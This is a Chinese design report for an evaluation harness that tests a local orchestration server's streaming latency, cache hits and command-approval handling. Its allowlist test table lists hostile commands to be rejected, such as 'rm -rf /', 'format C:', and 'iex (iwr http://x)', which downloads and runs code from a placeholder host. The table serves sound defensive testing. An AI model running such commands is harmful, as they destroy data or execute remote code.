# 35 — R7 评测脚手架 `scripts/eval/t3-eval.mjs` 实施设计（架构、CLI、场景、鲁棒性）

- 日期：2026-12-20 · 分支：`feat/autonomous-dev` · 角色：`r7-eval-design`（只写本报告）
- 方法/来源：只读通读 `docs/superpowers/plans/2026-12-20-r7-minimax-eval.md`（下称“计划”，`:7-48`）、`docs/autonomous-dev/EVALUATION.md`、`.claude/skills/product-evaluation/SKILL.md`；`src/t3/{rpc,rpc-backend,protocol-v2,discovery,cli,auth,remote}.ts`；`tests/verify-bundle.test.ts`、`eslint.config.mjs`、`tsconfig.json`、`vitest.config.mts`；本机只读 `t3 --help/--version/where t3.cmd`（2026-12-20）与 Node 全局检查。**未**发起网络/WS/模型请求，**未**执行任何 `t3` 写操作。计划中主协调者 2026-12-20 的探针输出下称“计划探针”，沿用其 `[亲自验证]` 结论但不重复实测。

## 1. 三种架构对比与结论

| 架构 | KV/TTFT | 审批往返 | 零依赖/脱离 Obsidian | 判定 |
| --- | --- | --- | --- | --- |
| (A) 纯 Node 22 原生 `WebSocket`+`fetch` 直连 RPC v2 | 可控到事件级（流式增量、`provider-turn.updated`） | 可（`runtime-request.respond`） | 是，`node scripts/eval/t3-eval.mjs` 直接跑 | **采用（确认计划选择）** |
| (B) 外包 `t3 thread start --wait --json` / `thread show --json` | 否（只有最终 reply；计划:11 记录 `show --json` 无 tokenUsage） | 否（`--help`：需审批时 `--wait` 退出码 2，无代答通道）[亲自验证 2026-12-20 本机 `t3 thread start --help`] | 是，但依赖本机 CLI 路径/PATH | 仅作运行报告的人工复现步骤 |
| (C) vitest 导入插件 TS 模块 | 部分 | 部分 | 否：Node 22.23.1 直接 `import('./src/t3/protocol-v2.ts')` 报 `ERR_MODULE_NOT_FOUND`（`./rpc` 无扩展名），`import('./src/t3/rpc.ts')` 报 `ERR_UNSUPPORTED_TYPESCRIPT_SYNTAX`（构造器参数属性）[亲自验证 2026-12-20]；`rpc-backend.ts` 依赖 `window.setTimeout`（`src/t3/cli.ts:55`）与 vitest `obsidian` 别名 | 仅作后续契约测试可选，不进 R7 |

- Node `v22.23.1` 下 `WebSocket`、`fetch` 均为内建 `function` [亲自验证 2026-12-20 `node -e`]；`tsconfig.json` 仅含 `src/**/*.ts` 与 `tests/**/*.ts`，`.mjs` 不进 typecheck [源码确认]；`eslint.config.mjs` 覆盖 `**/*.mjs`（`no-unused-vars` 报错，`npm run lint` 为 `--max-warnings=0`）[源码确认]。
- 采用 (A) 的两项附加要求：① 复刻 `src/t3/rpc.ts:42-151` 帧协议——请求 `id` 为 `String(++n)`；`Chunk` 每个必须回 `Ack`；服务端 `Ping` 回 `Pong`（客户端每 15s `Ping`、10s 无 `Pong` 即断）；`Defect`/坏 JSON 即关闭；unary 请求 15s 超时（`:135`）；`Exit` Failure 提取 `cause.reasons[].error.{detail,message}` 并脱敏（`rpc.ts:17-29`）。② 命令 payload 从 `rpc-backend.ts:1040-1074`（`thread.create`/`message.dispatch`）与 `:1149-1163`（`runtime-request.respond`）抄录，不凭计划摘要硬编码 [源码确认]；已知缺口：`t3 thread stop` 未纳入验证，超时线程随 `project remove --force` 删除（见 §5）。与 34 号协议笔记（同轮 protocol-scout）核对一致，差异已并入 §3/§4：`assistant_message.text` 为累计全文、run 以 `userMessageId` 关联、`turnTokenUsage` 路径待探测、`approval_request` 不含命令本体、命令需剥离尾部 `\ncwd` 行。

## 2. CLI 合同、退出码、stdout 摘要与报告 Schema

| 参数 | 默认 | 规则 |
| --- | --- | --- |
| `--provider` | `codex` | 非空；须为 `server.getConfig` 中 `instanceId` |
| `--model` | `minimax-cn/MiniMax-M3.1-Flash` | 非空；须为该 provider `status==="ready"` 下的 `models[].slug`（`protocol-v2.ts:105-108,139-152`） |
| `--scenarios` | `kv-cache,tool-approval` | 逗号分隔、去重、保序；未知/空 → exit 2 |
| `--out <json>` | 无 | 可选；给出则写 UTF-8（自动 `mkdir -p` 父目录） |
| `--timeout-ms` | `120000` | 每轮/每场景上限；整数且 ≥1000，否则 exit 2 |
| `--dry-run` / `--self-test` / `--help` | 关 | 三者与其它非法组合（如 `--dry-run --self-test`）→ exit 2；`--help` 单独出现优先 exit 0 |

- 支持 `--flag value` 与 `--flag=value`；未知 flag、缺值、重复冲突值 → exit 2（stderr 脱敏后一行错误）。退出码：**0** = `ok===true`（全部场景 checks 通过且 cleanup 三步均 true）或 help/dry-run/self-test 通过；**1** = 评测已进入执行但 `ok===false`（断言失败、超时、WS 断开、preflight/模型缺失、清理失败；有 `--out` 仍尽量写出报告）；**2** = 用法错误；self-test 失败为 1。
- stdout 摘要（人类可读、不含 token/ticket/wsUrl；每场景若干行）：第一行 `t3-codian-eval/v1 ok=<bool>`；`server: <origin> (<serverVersion>, protocol <n>)`；`config: provider=… model=… scenarios=… timeoutMs=…`；`[kv-cache] PASS|FAIL thread=… durationMs=…` + 每轮 `turnN: status=… ttftMs=… totalMs=… inputTokens=… cachedInputTokens=… cacheHitRatio=… replyOK=…` + `checks: k=v …`；`[tool-approval] …` + `approval: observed=… decision=… latencyMs=… command="…" (source=…)` + `tool: completed=… outputContainedMarker=… ttftMs=… totalMs=…` + `usage: providerTurn input=… cached=… ratio=… ; aggregate input=… cached=… ratio=…`；末尾 `cleanup: projectRemoved=… sessionRevoked=… tempDirRemoved=…` 与 `report: <path|(not written)>`。
- 报告 JSON `schema:"t3-codian-eval/v1"`（`--out` 内容；字段均必现，缺值用 `null`/`false`）：
```jsonc
{ "schema":"t3-codian-eval/v1", "generatedAt":"ISO", "durationMs":0, "ok":true,
  "server": { "origin":"http://127.0.0.1:3773", "serverVersion":"…", "orchestrationProtocolVersion":2 },
  "config": { "provider":"codex", "model":"…", "scenarios":["kv-cache","tool-approval"], "timeoutMs":120000,
              "platform":"win32", "node":"v22.23.1", "t3CliVersion":"…", "harnessVersion":"t3-codian-eval/v1" },
  "cleanup": { "projectRemoved":true, "sessionRevoked":true, "tempDirRemoved":true, "errors":[] },
  "scenarios": [ /* 每项见下 */ ] }
// kv-cache: { "name":"kv-cache","ok":true,"error":null,"threadId":"…","runtimeMode":"approval-required",
//   "startedAt":"ISO","finishedAt":"ISO","durationMs":0,"turns":[ Turn, Turn ],
//   "checks":{"turnsCompleted":true,"turn1Reply":true,"turn2Marker":true,"turn2CacheHit":true} }
// Turn: { "index":1,"prompt":"…","dispatchAt":"ISO","dispatchMs":0,"ttftMs":0,"ttftSource":"stream|final|none",
//   "streamed":true,"totalMs":0,"runStatus":"completed","runId":"…","reply":"…",
//   "providerTurn":{"id":"…","status":"completed","tokenUsageEvents":1,"tokenUsage":{"inputTokens":0,"cachedInputTokens":0,
//       "cacheCreationTokens":null,"outputTokens":0,"reasoningOutputTokens":0,"usedTokens":0,"maxTokens":0,"updatedAt":"ISO"}},
//   "turnTokenUsage":{"usageScope":"main_agent","inputTokens":0,"cachedInputTokens":0,"cacheCreationTokens":0,
//       "reasoningTokens":0,"outputTokens":0,"hasSubagents":false,"models":["…"],"usageStatus":"complete"} | null,
//   "cacheHitRatio":0.2534 | null, "checks":{"completed":true,"replyExpected":true,"kvCacheObserved":true|null} } // Turn1 该字段为 null
// tool-approval: { "name":"tool-approval","ok":true,"error":null,"threadId":"…","runtimeMode":"approval-required",
//   "startedAt":"ISO","finishedAt":"ISO","durationMs":0,"prompt":"…","dispatchAt":"ISO","dispatchMs":0,
//   "approval":{"observed":true,"kind":"command","requestId":"…","command":"…","commandSource":"runtime-request|turn-item",
//       "harmless":true,"harmlessReason":"allowlisted-echo","decision":"accept","approvalRequestAt":"ISO",
//       "approvalRespondedAt":"ISO","approvalLatencyMs":0,"resolvedAt":"ISO","resolvedDecision":"accept",
//       "approvalResolveLatencyMs":0,"requestsSeen":1,"requestsResponded":1},
//   "commandExecution":{"observed":true,"status":"completed","output":"…","outputContainsMarker":true,"startedAt":"ISO","completedAt":"ISO"},
//   "ttftMs":0,"ttftSource":"stream|final|none","streamed":true,"totalMs":0,"runStatus":"completed","runId":"…","reply":"…",
//   "providerTurn":{…同上…},"turnTokenUsage":{…同上|null},"cacheHitRatio":0.67|null,"turnAggregateCacheHitRatio":0.35|null,
//   "checks":{"approvalObserved":true,"commandHarmless":true,"decisionAccepted":true,"requestsAnswered":true,
//       "commandCompleted":true,"outputContainsMarker":true,"replyContainsMarker":true,"runCompleted":true,"usageCachedReported":true} }
```

## 3. 场景 `kv-cache`

- 新线程：`thread.create` 按 `rpc-backend.ts:1040-1053`，`threadId` = uuid，`title:"eval kv-cache"`，`runtimeMode:"approval-required"`，`interactionMode:"default"`，`modelSelection:{instanceId:provider,model}`，`branch:null`，`worktreePath:null`，`createdBy:"user"`，`creationSource:"web"`。随后 `orchestration.subscribeThread {threadId, acceptBoundedSnapshot:true, acceptCompactTurnItems:true, acceptDeferredWork:true, requestCompletionMarker:true}`（`rpc-backend.ts:555-562`），等首个 `kind:"synchronized"`（初始 `snapshot` 只确认线程存在，不计时），10s 超时 [设计建议]。
- 精确提示词：Turn 1 `Remember this token for my next message: KV-MARKER-7421. Reply with exactly: EVAL-TURN-1`；Turn 2 `What token did I ask you to remember? Reply with the token only.`（两轮都记录在报告 `prompt` 中便于复现）。
- 派发：`dispatchAt` 在 `orchestration.dispatchCommand {type:"message.dispatch", commandId, threadId, messageId:uuid, text, attachments:[], modelSelection:{instanceId, model}, dispatchMode:{type:"start_immediately"}, createdBy:"user", creationSource:"web"}`（`rpc-backend.ts:1063-1074`）调用前一刻记本地时刻；`commandId = ${evalId}:${threadId}:msg:${n}`（确定性，不重发）。
- 轮次绑定与终止：`run.created`/`run.updated` 载荷为 `{id, status, userMessageId?}`（`protocol-v2.ts:938-941`、`src/t3/transcript.ts:37-46` [源码确认]）；优先按 `userMessageId===messageId` 绑定本轮 run（`messageId` 为 `message.dispatch` 所发 id），缺失时取 dispatch 返回 `sequence` 之后首个 `run.created`，再退化为首个新 `payload.id`（与上轮不同）/时间窗；只统计 `runId` 匹配的 `turn-item.updated`/`provider-turn.updated`/`run.updated`；活动集含 `waiting`（审批等待≠结束，`protocol-v2.ts:434`），终态 `completed|failed|cancelled|interrupted`，探针中终态 `run.updated` 是回合最后事件（34 报告:67-68,142 [文档描述]）。
- TTFT：首个 `turn-item.updated` 且 `payload.type==="assistant_message"` 且 `payload.text` 去空白非空（`text` 是累计全文而非增量片段，按 `messageId ?? id` 去重，终态消息不被更短/迟到更新覆盖；`protocol-v2.ts:438-481`、34 报告:69）→ `ttftMs = 收到时刻 - dispatchAt`，`ttftSource:"stream"`，`streamed = payload.streaming===true || 首个 text.length < 最终 reply.length`。若 run 终止前无非空流式更新（快模型可能只发终态），回退到最终回复首次出现的事件（`message.updated`/终态 `assistant_message`/快照）→ `ttftSource:"final"`、`streamed:false`；两者皆无 → `ttftSource:"none"`、`ttftMs:null`、check 失败。TTFT 口径写入 `ttftSource`，防止把总生成时长当首字 [设计建议]。
- 完成与快照：每轮等 run 终止（Turn 1 终止后再静置 ~300ms 再派发 Turn 2）；Turn 2 终止后 `GET /api/orchestration/threads/<id>/bounded?compactTurnItems=1&deferWork=1`，头 `Authorization: Bearer <token>` + `x-t3-orchestration-protocol: 2`（`rpc-backend.ts:615-618`）；`projection = raw.projection ?? raw`（`protocol-v2.ts:727-728`）。`providerTurn`（每轮）= 本轮 `provider-turn.updated` 按 `id` 合并（`tokenUsage` 后写覆盖，`null` 不擦除前值，同 `protocol-v2.ts:989-1000`；记录 `tokenUsageEvents` 次数），若快照 `projection.providerTurns[]` 有同 `id` 项则以快照为准，不盲取 `providerTurns[0]`；`turnTokenUsage` = 快照 `projection.turnTokenUsage ?? raw.turnTokenUsage`（承载位置计划:14 未写明，两处都探测；插件不解析该字段：`src/`、`tests/` 无引用 [源码确认]）。同一 providerTurn id 的多次更新是累计快照，绝不跨更新求和（34 报告:100-102）。
- 每轮指标：`inputTokens`、`cachedInputTokens`、`cacheCreationTokens`（providerTurn 有则取之，否则取 `turnTokenUsage.cacheCreationTokens`）、`outputTokens`、`reasoningOutputTokens`、`usedTokens`、`maxTokens`、`cacheHitRatio`、`ttftMs`、`ttftSource`、`streamed`、`totalMs`、`reply`、`checks`。`cacheHitRatio = inputTokens>0 且 cachedInputTokens 为有限数 ? round4(cachedInputTokens/inputTokens) : null`。
- 断言：Turn 1 completed 且 reply 含 `EVAL-TURN-1`；Turn 2 completed 且 reply 含 `KV-MARKER-7421`；`kvCacheObserved = turn2.cachedInputTokens > 0`（仅 Turn 2 计算，Turn 1 为 `null`），false 时 scenario `ok=false`（计划:30）；kv-cache 场景出现任何 pending runtime request → `decline` 并记 `unexpected-approval-request` 失败。
- 长上下文变体：**默认不加**，保持 2 轮最小成本。两轮已重发约 16k token 前缀，足以观测前缀缓存命中（计划探针 Turn 1 input 16170 / cached 4096）；加 ~30–50k padding 会成倍增加 token 成本与时长，且若用“读大文件”还需工具审批链路，测量对象也偏成“长上下文召回”。未来可加 opt-in 3 轮/`--kv-padding-chars` 并观察多块缓存与 `cacheCreationTokens`（列入 BACKLOG，不在 R7 增 flag）。

## 4. 场景 `tool-approval`

- 线程同上（`title:"eval tool-approval"`，`approval-required`）。提示词：`Use the shell tool to run exactly this command: echo T3-CODIAN-TOOL-OK. Then reply with only the command output.`（计划探针未记录原 prompt；如实运行后以实际为准并回写报告）[推测/设计建议]。
- pending 处理：`runtime-request.updated` payload 含 `{id,nodeId,providerTurnId,kind,status,decision?,responseCapability,createdAt,resolvedAt,…}`（计划:18）。`status==="pending"` 且 `!respondedIds.has(id)` → 登记，首次 pending 记 `approvalRequestAt = 本地接收时刻`；`status==="resolved"` → 记 `resolvedAt`/`resolvedDecision`，取消延迟定时器，永不再 respond。
- 命令提取顺序 `extractApprovalCommand(requestPayload, turnItems)`（对照 `protocol-v2.ts:542-551,623-661`、34 报告:86-92）：① 原始 payload 字符串依次 `detail.command` → `command` → `detail.input.command` → `detail.input.cmd` → `detail.params.command` → `detail.params.cmd`（首个非空字符串，不取 summarise 后的 `k=v`）；② `command_execution` turn item 取 `payload.command ?? (typeof payload.input==="string" ? payload.input : payload.input?.command ?? payload.input?.cmd)`，匹配 `(providerTurnId && item.providerTurnId===req.providerTurnId) || (nodeId && item.nodeId===req.nodeId)`，且 approval 有 `runId` 时候选无 `runId` 或同 `runId`，按 `ordinal` 升序取最后；无匹配且恰有一个活动状态（`active|pending|running|starting|in_progress|streaming|preparing`）的 `command_execution` 则取它；③ `approval_request` item 仅提供 `requestId`/`runId` 约束与 `title/prompt`，**不含命令本体**（仅当其原始载荷确有字符串 `command` 时作末选）；都没有 → `command=null`。若命令带唯一尾部 `\ncwd <dir>` 行（`protocol-v2.ts:652-661`），剥离该行后再交白名单。每次 `turn-item.updated` 对尚无命令的 pending 重算；拿到命令立即判定；宽限 5s 仍无命令 → `decline`、原因 `command-unknown`、check 失败。
- 响应：每 requestId 恰好一次（`respondedIds` 集合）；多个 pending 各自独立、按到达顺序逐个 respond。`orchestration.dispatchCommand {type:"runtime-request.respond", commandId:`${evalId}:${threadId}:respond:${requestId}`, threadId, requestId, decision:"accept"|"decline"}`（`rpc-backend.ts:1154-1162`）；commandId 确定性（幂等），respond 超时/未知不盲重试，只记 `respondError`。
- 白名单 `harmlessApprovalCommand(raw) → {harmless, reason}`：**allowlist-first**（整串 exact-shape），未命中再分类危险原因。**关键陷阱**：计划危险子串含 `sh`，而观测命令 `"C:\Program Files\PowerShell\7\pwsh.exe" -Command 'echo T3-CODIAN-TOOL-OK'`（计划:18）同时含 `pwsh` 与 `PowerShell`（均含子串 `sh`），裸子串匹配会误拒绝；危险 token 判定须用词边界/独立 token 且仅在 allowlist 未命中后执行 [设计建议，源自计划:18]。
  - 允许正则（大小写不敏感，唯一一族）：`^(?:"[A-Za-z]:\\[^"\r\n]*\\pwsh\.exe"|pwsh(?:\.exe)?)\s+-Command\s+(?:'echo T3-CODIAN-TOOL-OK'|"echo T3-CODIAN-TOOL-OK")$`；即仅 `pwsh`（带引号绝对路径或裸命令）+ `-Command` + 单/双引号包裹的 `echo T3-CODIAN-TOOL-OK`，不接受其它 flag/exe/元字符/换行/`$`/反引号。
  - accept 用例：`"C:\Program Files\PowerShell\7\pwsh.exe" -Command 'echo T3-CODIAN-TOOL-OK'`（观测原串）、`-command` 小写 flag、`pwsh.exe -Command "echo T3-CODIAN-TOOL-OK"`、`pwsh -Command 'echo T3-CODIAN-TOOL-OK'`；双反斜杠路径变体 "C:\\Program Files\\PowerShell\\7\\pwsh.exe" -Command 'echo T3-CODIAN-TOOL-OK'（正则路径段 `[^"\r\n]*` 应同时接受单/双反斜杠）
  - reject 用例：观测串后接 `; rm -rf /`、`| curl http://x`、`&& del /s /q *`、`> out.txt`；`pwsh -Command "echo $(Remove-Item -Recurse .)"`；反引号包裹命令；串尾 `\n` 换行注入；`pwsh -Command 'rm -rf ~'`；`cmd /c echo T3-CODIAN-TOOL-OK`；`bash -c 'echo T3-CODIAN-TOOL-OK'`；`powershell.exe -Command 'echo T3-CODIAN-TOOL-OK'`；`pwsh -NoProfile -Command 'echo T3-CODIAN-TOOL-OK'`；`iex (iwr http://x)`；`Invoke-WebRequest http://x`；`curl http://x`；`wget http://x`；`del /f /q notes`；`format C:`；`echo T3-CODIAN-TOOL-OK`（无 pwsh，严格拒绝）；空串/空白/`null`/`undefined`。
- 指标：`approvalObserved`、`kind`、`command`、`commandSource`（`runtime-request`|`turn-item`）、`harmless`、`harmlessReason`、`decision`、`approvalRequestAt`、`approvalRespondedAt`（respond dispatch 返回 Success 的本地时刻）、`approvalLatencyMs = max(0, respondedAt - requestAt)`、`resolvedAt`、`approvalResolveLatencyMs`、`requestsSeen`、`requestsResponded`；`commandExecution {status, output(截断≤2000 字符), outputContainsMarker, startedAt, completedAt}`；`ttftMs`/`ttftSource`/`streamed`/`totalMs`/`runStatus`/`reply`；`providerTurn`（工具轮最后快照）与 `turnTokenUsage`（聚合）**双报**，另记 `providerTurn.tokenUsageEvents`（计划探针同轮两次 `provider-turn.updated`：cached 189 → 11068，最终 providerTurn cached 11068；聚合 input 32047/cached 11257 [计划探针形状示例，实际以本轮 `--out` 为准]）。
- 断言（即 `checks` 键）：`approvalObserved`、`commandHarmless`、`decisionAccepted`、`requestsAnswered`（requestsResponded===requestsSeen）、`commandCompleted`（status==="completed"）、`outputContainsMarker`（output 含 `T3-CODIAN-TOOL-OK`）、`replyContainsMarker`（reply 含 `T3-CODIAN-TOOL-OK`）、`runCompleted`、`usageCachedReported`（providerTurn.tokenUsage.cachedInputTokens 为有限数或 turnTokenUsage.cachedInputTokens 存在）。

## 5. 鲁棒性与失败模式

- Windows CLI 调用：复刻 `src/t3/cli.ts:9-24` 的 `cliInvocation`——win32 且 `.cmd/.bat` 时用 `process.env.ComSpec ?? System32\cmd.exe` 参数 `['/d','/v:off','/s','/c','"'+quoted+'"']` + `windowsVerbatimArguments`，参数含 `" % & | < > ^ ! \r \n` 直接拒绝；`spawn(...,{shell:false,windowsHide:true,stdio:['ignore','pipe','ignore']})`；stdout 上限 4 MB；超时用 `taskkill /PID <pid> /T /F`（`cli.ts:37-47`）。t3 可执行解析：`T3CODE_HOME`（仅绝对路径）或 `<home>/.t3/bin/t3.cmd`（win）/`t3`（POSIX），否则 `PATH`（`discovery.ts:61` 起）[源码确认 + 亲自验证本机 `where t3.cmd` 命中 `<home>\.t3\bin\t3.cmd`]。
- Origin 守卫：`T3CODE_HOME`（仅绝对路径）否则 `os.homedir()/.t3`；候选 `userdata/server-runtime.json` → `userdata/dev/server-runtime.json`（`discovery.ts:237-241`）；`validateLoopbackOrigin` 语义（http/https、回环 host、无用户名密码、路径、查询或片段，`discovery.ts:35-49`、`remote.ts:8-14`），**在任何 Bearer 发送前**拒绝非回环；`GET /.well-known/t3/environment` 取 `{serverVersion, orchestrationProtocolVersion}`，协议必须 `=== 2`；`pid` 存活检查可选（`discovery.ts:252`）。
- 会话/票据：`t3 auth session issue --scope orchestration:read --scope orchestration:operate --ttl 15m --label t3-codian-eval-<epochMs> --json` → 仅内存持有 `{sessionId, token}`；ticket `POST /api/auth/websocket-ticket/rpc`（Bearer；404 回退 `/api/auth/websocket-ticket`，`rpc-backend.ts:253-266`），**每个场景开 WS 前现取**（ticket TTL 5m，报告 21:53）；ws URL 仅 http→ws/wss + `orchestrationProtocol=2` + `wsTicket=<ticket>`（`rpc-backend.ts:270-273`），绝不打印。
- 预检：`server.getConfig`（`rpc-backend.ts:879-881`）确认 provider 就绪且模型存在，否则 `model-not-available`、不建线程仍清理。项目：`fs.mkdtemp(path.join(os.tmpdir(),'t3-codian-eval-'))` → 写 `notes/eval-note.md` 无害 fixture → `t3 project add <dir> --title t3-codian-eval-<ts>`（`--help` 无 `--json`，[亲自验证]）；projectId 用 `GET /api/orchestration/shell?omitIdleSubagents=1&omitOlderSettled=1` 的 `projects[].workspaceRoot` 与临时目录 realpath/大小写不敏感匹配（同 `rpc-backend.ts:340-347`）；匹配不到再从 `project add` stdout 抓 UUID；仍失败 → `project-add-parse-failure`（`t3 project remove <project> --force` 接受 id 或 workspace root，[亲自验证 `--help`]）。
- 清理（`finally`，每步独立 try/catch，绝不抛出）：① `t3 project remove <projectId||tempDir> --force` → `projectRemoved`；② `t3 auth session revoke <sessionId>` → `sessionRevoked`；③ `fs.rm(tempDir,{recursive:true,force:true})` → `tempDirRemoved`；含 token 的错误串经脱敏写入 `cleanup.errors[]`。`ok = scenarios 全 ok && 三项清理均 true`；`--out` 在清理后写出（含 cleanup 结果）。进程被强杀时 finally 不执行——运行报告需附 `t3 auth session list --json` 与 `t3 project remove --force` 手工补救命令。
- 失败模式与记录错误码：`server-not-found` / `non-loopback-origin` / `protocol-mismatch`（exit 1）；`project-add-parse-failure`；`ws-disconnected`（`close`/`error` 拒绝所有等待，记 `wsCloseCode`/`wsCloseReason`；不做自动重连）；`model-not-available`；`timeout`（每轮/每场景 `--timeout-ms`；unary RPC 另受 15s 上限，`rpc.ts:135`）；`resync-required`（收到 `kind:"snapshot-required"` 且不实现 reducer → 失败该场景）；`unexpected-approval-request`；`approval-not-observed`；`tool-request-never-arrives`（run 终止仍无 pending，如模型直接文字回复）；`non-harmless-command`（decline + fail）；`command-unknown`。超时后不尝试停止线程，直接 cleanup。
- 脱敏：`.mjs` 内联复刻 `src/t3/rpc.ts:9-15`（`Bearer|DPoP …`、查询/键值 `wsTicket|ticket|token|access_token|subject_token|refresh_token|pairingCode|code|secret=`、JSON 与转义 JSON 键值），并传 `secrets:[token, ticket]` 做字面量替换；所有错误、命令输出、摘要与报告字段先经 `redactSensitiveText`；报告 `config` 无 token、`server` 无 ticket，不记录 wsUrl/请求头/Authorization。`command` 原样保留用于审计但过脱敏。
- 并发：单事件循环；多个 pending 请求各自独立按到达序 respond；`respondedIds` 幂等；resolved 帧永不再 respond；重复/乱序同 id 帧以最新 `status` 为准；commandId 全部确定性，不盲重试。

## 6. 可测纯函数与 `--self-test` / `--dry-run`

- 命名导出 + CLI 守卫（`import.meta.url === pathToFileURL(process.argv[1]).href`；测试导入不触发 CLI；eslint 零 warning）：`parseEvalArgs(argv)`（支持两种 flag 形式，非法抛带码错误）、`harmlessApprovalCommand(cmd)`、`extractApprovalCommand(request, turnItems)`、`redactSensitiveText(text, secrets=[])`、`cacheHitRatio(usage)`、`round4`、`isLoopbackOrigin(origin)`、`ttftFromEvents(events, dispatchAt)`、`summarizeReport(report)`、`validateReport(report)`、`runSelfTest()`。
- `--self-test`：约 30–40 例纯函数断言（§4 accept/reject 全表、脱敏 5 类、ratio 0/缺字段、参数解析与错误、loopback、命令提取序、TTFT stream/final/none、summary 不含 secret），逐例 `PASS|FAIL name`；全过 exit 0，任一失败 exit 1；不触网、不写文件、不调用 `t3`。
- `--dry-run`：只解析校验参数，不调 `t3`/不触网/不写报告/不建目录；打印解析后配置、场景与将执行步骤（origin 候选、预检 RPC、清理顺序）与报告骨架说明；exit 0；与非法参数或 `--self-test` 并用 → exit 2。
- `tests/t3-eval.test.ts`：导入纯函数（同 `tests/verify-bundle.test.ts:2`；coverage 仅 `src/**`，不影响阈值）+ `spawnSync(process.execPath, ['scripts/eval/t3-eval.mjs','--dry-run'|'--self-test'])` 断言 exit 0 与关键输出；`--scenarios nope`、`--timeout-ms 0` 断言 exit 2；绝不触网/调 `t3`。

## 7. EVALUATION.md 指标定义与 caveat

| 指标 | 定义 |
| --- | --- |
| `ttftMs` | dispatch 前本地时刻 → 首个非空 `assistant_message` 增量事件；`ttftSource:"final"` 为回退（含生成完成耗时，非严格首字），用 `ttftSource` 区分 |
| `totalMs` | dispatch 前 → run 终止事件（completed/failed/…） |
| providerTurn 用量 | `providerTurns[].tokenUsage` 最后快照：`inputTokens/cachedInputTokens/outputTokens/reasoningOutputTokens/usedTokens/maxTokens/updatedAt`（`protocol-v2.ts:335-352`） |
| `cacheHitRatio` | `cachedInputTokens / inputTokens`，4 位小数；inputTokens≤0 或字段缺失 → `null` |
| `turnAggregateCacheHitRatio` | `turnTokenUsage.cachedInputTokens / turnTokenUsage.inputTokens`（聚合口径，与 providerTurn 分列） |
| `approvalLatencyMs` | 首个 pending 事件本地接收 → `runtime-request.respond` dispatch Exit Success 返回；另报 `approvalResolveLatencyMs`（→ resolved 事件） |
| `tokenUsageEvents` | 同 provider turn 的 `provider-turn.updated` 次数（工具轮可能 2 次，见 §4） |

Caveat：(1) 每场景单次样本，无统计显著性，TTFT 受服务端排队/provider 网络/系统提示影响，不可作 SLA；(2) 缓存由 provider 侧前缀缓存决定，命中粒度按块（计划探针 input 16170 → cached 4096），约 16k 输入中系统提示占大头，命中率≠对话历史缓存率；(3) `turnTokenUsage` 是聚合（工具轮跨 2 次 provider 调用），不能与 `providerTurns[].tokenUsage` 混用；(4) 仅 Windows 11 + 本机 nightly `0.1.18-nightly.20261219.6491` + `codex` provider + 纯 RPC（非隔离 Obsidian UI），不代表 claudeAgent/远端/其它平台；(5) `--self-test` 通过只证明纯函数正确，真实数字仅取自 `--out` JSON。

## 关键结论

- 确认架构 (A)：纯 Node 22 原生 WS/fetch 是唯一能同时测流式 TTFT、token 缓存与审批往返且零依赖的方案；(B) 无 tokenUsage/审批代答，(C) 在 Node 22.23.1 下无法直接导入插件 TS（亲测报错）；实现须以源码为准而非计划摘要：帧协议从 `src/t3/rpc.ts:42-151` 复刻、命令 payload 从 `rpc-backend.ts:1040-1074,1149-1163` 抄录、`projectId` 经 `/api/orchestration/shell` 匹配（`t3 project add` 无 `--json`、`t3 project list` 不存在）。
- 两处易踩陷阱已给出解法：白名单须 allowlist-first（否则 `pwsh`/`PowerShell` 被 `sh` 子串误杀）；TTFT 必须带 `ttftSource:stream|final` 标记回退值；工具轮须分报 `providerTurn.tokenUsage`（最后快照）与 `turnTokenUsage`（聚合）。
- 长上下文变体默认不做：两轮最小提示已能观测前缀缓存命中，长变体成本高且改变测量对象，列为后续 opt-in 任务。
- 失败路径与清理同等重要：所有超时/断开/无命令场景都进入同一 `finally`（project remove → session revoke → temp dir），`ok` 把清理并入，报告与摘要全程脱敏。

## 建议进入 BACKLOG

| ID | 任务 | U | I | E | F | D | M | R | Priority | 理由 |
| --- | --- | ---: | ---: | ---: | ---: | ---: | ---: | ---: | ---: | --- |
| BL-063 | 评测脚手架长上下文/多轮缓存变体：opt-in 3 轮或 `--kv-padding-chars`，测多块缓存与 `cacheCreationTokens` | 3 | 2 | 0.8 | 4 | 2 | 1 | 1 | **4.80** | 补“单块 4096 命中”之外的前缀缓存证据；单次成本高故默认关闭 |
| BL-064 | 多 provider/模型评测矩阵与重复样本：`claudeAgent` `MiniMax-M3.1-Flash[1m]`、`minimax-cn/MiniMax-M4`，N=3 取中位数并设成本上限 | 3 | 3 | 0.85 | 4 | 2 | 2 | 2 | **5.10** | 降低单样本偶然性、覆盖 provider 差异；依赖 R7 脚手架稳定后再做 |
| BL-065 | 评测结果台账：将每轮 `--out` 摘要（TTFT/token/缓存/审批延迟）归档到版本化 `eval-ledger` 并对比上一轮 | 2 | 2 | 0.9 | 3 | 1 | 1 | 1 | **3.60** | 让 EVALUATION 的历史数字可跨轮比较；`.autonomous-dev/` 报告目前不入库 |

## 待验证问题

1. `t3 project add <path>` stdout 是否输出项目 ID/JSON（写操作未实测）；harness 以 shell 快照匹配为主路径是否在本机稳定？
2. `runtime-request.updated` 是否总携带可提取命令（`detail.command` 等），还是必须先靠 `command_execution` turn item 关联？观测命令在不同重跑中格式是否稳定（`pwsh.exe` 绝对路径/引号/大小写）？
3. 快速小模型下 `assistant_message` 是否有流式中间态（决定 `ttftSource` 多为 `stream` 还是 `final`）；WS 载荷中命令路径是单反斜杠还是双反斜杠（计划:18 为 JSON 转义写法，`JSON.parse` 后应为单反斜杠；正则与自测同时覆盖两种）？
4. `turnTokenUsage` 的承载位置（`projection.turnTokenUsage` 还是响应顶层）与口径（纯文本两轮线程是整线程累计还是每 run 聚合；计划探针只覆盖工具轮）？
5. 超时线程不显式停止（无已验证的 `thread.stop` 契约）直接 `project remove --force` 是否总能在服务端及时释放 provider 侧运行/计费？是否需要在 harness 中超时后补发 `thread.stop`/`run.interrupt`？

## 实施清单（给 harness 作者，按优先级）

1. 导出纯函数与 `isMain` 守卫；先写 §4 accept/reject 表与 §6 脱敏/ratio/参数/loopback/提取序/TTFT 的 `--self-test` 用例；实现 `parseEvalArgs`+`--help`+`--dry-run`（exit 0/2 语义）+ redaction；确认 PowerShell 与 Git Bash 下 `--self-test`/`--dry-run` 均 exit 0。
2. CLI 调用层（`cliInvocation` 复刻、超时/taskkill、stdout 上限）；origin 发现 + 回环守卫 + `/.well-known/t3/environment` 协议 2 检查。
3. 会话签发/撤销、ticket 获取与回退、WS 帧层（Request/Chunk+Ack/Pong/Exit/Interrupt/超时/断开拒绝）。
